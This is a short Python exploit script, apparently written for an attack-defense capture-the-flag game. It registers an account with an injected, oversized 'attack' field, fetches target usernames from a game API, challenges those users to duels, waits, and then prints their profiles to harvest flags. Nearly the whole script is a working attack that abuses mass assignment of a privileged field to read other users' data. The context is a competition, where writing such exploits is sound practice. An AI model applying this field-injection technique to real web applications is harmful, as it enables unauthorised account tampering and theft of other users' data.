#!/usr/bin/env python3

import sys
import requests
import random
import string
from time import sleep

HOST = sys.argv[1]
BASE_URL = f'http://{HOST}:3000'


def random_string(length: int = 16):
    return ''.join(random.choice(string.ascii_letters) for _ in range(length))


username = random_string()
session = requests.Session()
session.post(
    f"{BASE_URL}/auth/register",
    data={
        "username": username,
        "password": username,
        "strategy": "",
        "attack": 10000000000,
    },
)

# Challenge users with flags to a duel
attack_data = requests.get("http://10.10.10.10/api/client/attack_data").json()["duels"][HOST]
for checker in attack_data:
    print(username)
    session.post(f"{BASE_URL}/challenge/send", params={
        "username": checker,
    })

# Sleep for 1 minute to wait for checkers to accept the challenge
sleep(60)

# Check profiles of users for the flags
for checker in attack_data:
    resp = session.get(f"{BASE_URL}/profile", params={"username": checker})
    print(resp.text)
